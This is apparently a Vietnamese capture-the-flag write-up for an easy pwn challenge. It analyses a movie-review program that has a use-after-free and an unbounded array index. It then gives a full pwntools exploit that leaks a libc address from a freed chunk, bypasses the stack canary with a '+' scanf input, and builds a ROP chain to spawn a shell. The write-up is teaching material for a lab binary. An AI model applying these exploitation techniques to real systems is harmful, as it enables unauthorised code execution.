# [CTF] - [pwn2]

> **Meta Info**
> - **Author:** Hoan (KMA)
> - **Difficulty:** Easy


---

## PHẦN 1: PHÂN TÍCH BÀI (Challenge Analysis)

### 1. Thông tin chung & Checksec
- **File nhận được:** `pwn2 pwn2.c libc.so.6 `  
- **Kết quả checksec:**
  ```bash
      Arch:     amd64-64-little
      RELRO:    Full RELRO
      Stack:    Canary found
      NX:       NX enabled
      PIE:      PIE enabled

### 2. Phân tích tĩnh :
Mới vô `main` chương trình cho ta chọn các `op` tương ứng với các `case` . Khi chọn `1`  sẽ là `writereview()` :
```
void writereview()
{
    unsigned int movie = 0;
    puts("\nHow many movie you want to write review(max is 5 though)");
    scanf("%d",&movie);
    if(movie <= 5) 
    {
        for(int i =0 ;i<movie;i++)
        {
            puts("how long is your review?");
            scanf("%d",&size[i]);
            review[i] = (char*) malloc(size[i]);
            puts("Give us some of your thought on the movie!!!");
            read(0,review[i],size[i] - 1);
        }

    }    
}
```
- Cho ta nhập tối đa 5 phần tử trong mảng `move` , sau đó cho nhập từng `size` để `malloc` riêng biệt , sau đó cho ghi dữ liệu vào ô đó . 
- `op 2` In tất cả những gì có trong mảng mà `op` trên đã `malloc` :
```
void ReviewTheReview()
{
    unsigned int i ;
    puts("Which review you want to look back!!!!");
    scanf("%u",&i);
    if(i<5)
    {
        puts(review[i]);
    }
}
```
- `op 3` `Free` dữ liệu của mảng , đặc biệt là không xóa con trỏ --> Ví dụ mặc dù `rw[1]` đã bị xóa nhưng vẫn có thể đọc = `op2` vì vậy có thể leak được gì đó ở đây :
```
void removeReview()
{
    unsigned int i;
    puts("\nwhich review you want to remove??");
    scanf("%u",&i);
    if(i<5 && review[i])
    {
        free(review[i]);
    }
}
```
Còn `op4` cho ta nhập 1 -> 10 phần tử vô mảng `lucky` với biến đếm `lucky_index` không bị `reset` mỗi lần nhập . 
```
case 4:
                puts("\nTHIS IS JUST A MINI GAME , THE PRIZE IS NOTHING BUT THE CONTENT OF SOME FLAG\n");
                puts("\nHOW MANY NUMBER YOU WANT TO BET?(max is 10 tho)");
                scanf("%d",&n_guest);
                if(n_guest <= 10)
                {	
                    for(int i = 0;i < n_guest;i++)
                    {
                        scanf("%ld",&lucky[lucky_index++]);
                    }
                }
                break;
```


## PHẦN 2: HƯỚNG VÀ CÁCH GIẢI :
---
### 1. Ý tưởng :
- Đầu tiên ta đã biết `free` đã có vấn đề , vậy nên giờ sẽ hướng `leak` gì đó trong bins trước 
- Nếu để ý ta có thể thấy , khi 1 `heap` bị `free` nó sẽ rơi xuống các bins để có thể tái sử dụng . Điều ta quan tâm ở đây là phần dữ liệu của nó bị thay đổi như nào khi `free` 
- Sau khi tìm hiểu ta thấy khi bị phân vô vùng `unsortedbin` phần dữ liệu cũ của nó sẽ bị ghi đè `fd bk` là con trỏ tới vùng `chunk` trước và sau trong danh sách , nếu không có sẽ trỏ đến `main arena` , đó thực ra là địa chỉ của `libc` --> `leak_libc` 
- Nhưng trong bài này khi tạo 1 vùng dữ liệu đủ lớn để vô `unsortedbin` khi `free` nó gộp vô `top chunk` --> cần tạo thêm 1 vùng để có thể ngăn cách không cho nó gắn vào `top chunk` :
```
## tao 0 
p.sendlineafter(b'do?',b'1')
p.sendlineafter(b'though)\n',b'2')
p.sendlineafter(b'review?\n',b'1500')
p.sendafter(b'movie!!!',b'A' * 8)

## tao 1
p.sendlineafter(b'review?\n',b'20')
p.sendafter(b'movie!!!',b'A' * 8)

## xoa 0
p.sendlineafter(b'do?',b'3')
p.sendlineafter(b'remove??',b'0')

## doc 0 
p.sendlineafter(b'do?',b'2')
p.sendlineafter(b'look back!!!!',b'0')

## leak libc :
p.recvuntil('\n')
libc_leak = u64(p.recvuntil(b'\n',drop = True).ljust(8,b'\x00'))
libc.address = libc_leak - 0x219ce0
log.info(f'libc leak : {hex(libc_leak)}')
log.info(f'libc adr : {hex(libc.address)}') 
````
- Khi chọn `op 4` ta để ý nó cho nhập nhiều lần , mỗi lần 10 phần tử nhưng index của nó không giảm mỗi khi quay lại lần nhập mới :
```
  if(n_guest <= 10)
    {	
    for(int i = 0;i < n_guest;i++)
        {
        scanf("%ld",&lucky[lucky_index++]);
        }
    }
```
- Nghĩa là mỗi cứ mỗi lần nhập dữ liệu lại chảy từ từ xuống dưới vượt qua `lucky[10] ` , và đoán xem bên dưới nó là gì nào :
```
00:0000│ rsp 0x7ffdde53ee90 ◂— 0xa00000004
01:0008│-068 0x7ffdde53ee98 ◂— 0x100000002
02:0010│-060 0x7ffdde53eea0 —▸ 0x57fe071e8040 ◂— 0x400000006
03:0018│-058 0x7ffdde53eea8 ◂— 0x7b /* '{' */
04:0020│-050 0x7ffdde53eeb0 ◂— 0x6f0
05:0028│-048 0x7ffdde53eeb8 —▸ 0x7ffdde53f299 ◂— 0xe760560be8dc7b9d
06:0030│-040 0x7ffdde53eec0 —▸ 0x7ffdde5fa000 ◂— jg 0x7ffdde5fa047
07:0038│-038 0x7ffdde53eec8 ◂— 0x10101000000
08:0040│-030 0x7ffdde53eed0 ◂— 2
09:0048│-028 0x7ffdde53eed8 ◂— 0x178bfbff
0a:0050│-020 0x7ffdde53eee0 —▸ 0x7ffdde53f2a9 ◂— 0x34365f363878 /* 'x86_64' */
0b:0058│-018 0x7ffdde53eee8 ◂— 0x64 /* 'd' */
0c:0060│-010 0x7ffdde53eef0 ◂— 0x1000
0d:0068│-008 0x7ffdde53eef8 ◂— 0xe760560be8dc7b00
0e:0070│ rbp 0x7ffdde53ef00 ◂— 1
0f:0078│+008 0x7ffdde53ef08 —▸ 0x7542c8429d90 ◂— mov edi, eax
10:0080│+010 0x7ffdde53ef10 ◂— 0
11:0088│+018 0x7ffdde53ef18 —▸ 0x57fe071e958e (main) ◂— endbr64
12:0090│+020 0x7ffdde53ef20 ◂— 0x1de53f000
```
- Chỗ bắt đầu nhập là từ `0x7ffdde53eea8` --> ta có thể `override` được `RIP` và gọi `shell` = `libc` 
- Nhưng trước hết ta vẫn còn nỗi lo là `canary` vẫn ở đó sao ta có thể ghì đè hay leak nó ra hay chí ít là không đụng vào nó mà vẫn tới `RIP` 
- Do chương trình sử dụng scanf với `format %ld`, ký tự `+` và `-` được chấp nhận như dấu của một số nguyên.
Tuy nhiên, khi chỉ nhập riêng `+` hoặc `-` mà không có chữ số theo sau, quá trình chuyển đổi số sẽ thất bại. Khi đó, `scanf` không thực hiện phép gán giá trị mới vào biến đích, giúp giữ nguyên giá trị trước đó của biến .
- Hay nói cách khác là khi đến vùng của `canary` ta sẽ nhập `+` để có thể qua được mà không ghì đó dữ liệu 
```
p.sendlineafter(b'do?',b'4')
p.sendlineafter(b'tho)\n',b'10')
for i in range(10) : 
    p.sendline(b"123")

p.sendlineafter(b'do?',b'4')
p.sendlineafter(b'tho)\n',b'6')
p.sendline(b"+")
p.sendline(b"123")

pop_rdi = libc.address + 0x2a3e5
ret = libc.address + 0x29139
sys = libc.sym['system']
bin = next(libc.search(b'/bin/sh\x00'))

p.sendline(str(pop_rdi).encode())
p.sendline(str(bin).encode())
p.sendline(str(ret).encode())
p.sendline(str(sys).encode())
```

### 2. Kịch bản khai thác : 
```
#!/usr/bin/env python3

from pwn import *

exe = ELF("./pwn2_patched")
libc = ELF("./libc.so.6")
ld = ELF("./ld-linux-x86-64.so.2")

context.binary = exe

p = process(exe.path)

gdb.attach(p, gdbscript='''
    b *main+94
    c
''')
## tao 0 
p.sendlineafter(b'do?',b'1')
p.sendlineafter(b'though)\n',b'2')
p.sendlineafter(b'review?\n',b'1500')
p.sendafter(b'movie!!!',b'A' * 8)

## tao 1
p.sendlineafter(b'review?\n',b'20')
p.sendafter(b'movie!!!',b'A' * 8)

## xoa 0
p.sendlineafter(b'do?',b'3')
p.sendlineafter(b'remove??',b'0')

## doc 0 
p.sendlineafter(b'do?',b'2')
p.sendlineafter(b'look back!!!!',b'0')

## leak libc :
p.recvuntil('\n')
libc_leak = u64(p.recvuntil(b'\n',drop = True).ljust(8,b'\x00'))
libc.address = libc_leak - 0x219ce0
log.info(f'libc leak : {hex(libc_leak)}')
log.info(f'libc adr : {hex(libc.address)}') 


p.sendlineafter(b'do?',b'4')
p.sendlineafter(b'tho)\n',b'10')
for i in range(10) : 
    p.sendline(b"123")

p.sendlineafter(b'do?',b'4')
p.sendlineafter(b'tho)\n',b'6')
p.sendline(b"+")
p.sendline(b"123")

pop_rdi = libc.address + 0x2a3e5
ret = libc.address + 0x29139
sys = libc.sym['system']
bin = next(libc.search(b'/bin/sh\x00'))

p.sendline(str(pop_rdi).encode())
p.sendline(str(bin).encode())
p.sendline(str(ret).encode())
p.sendline(str(sys).encode())


p.sendlineafter(b'do?',b'5')



p.interactive()

```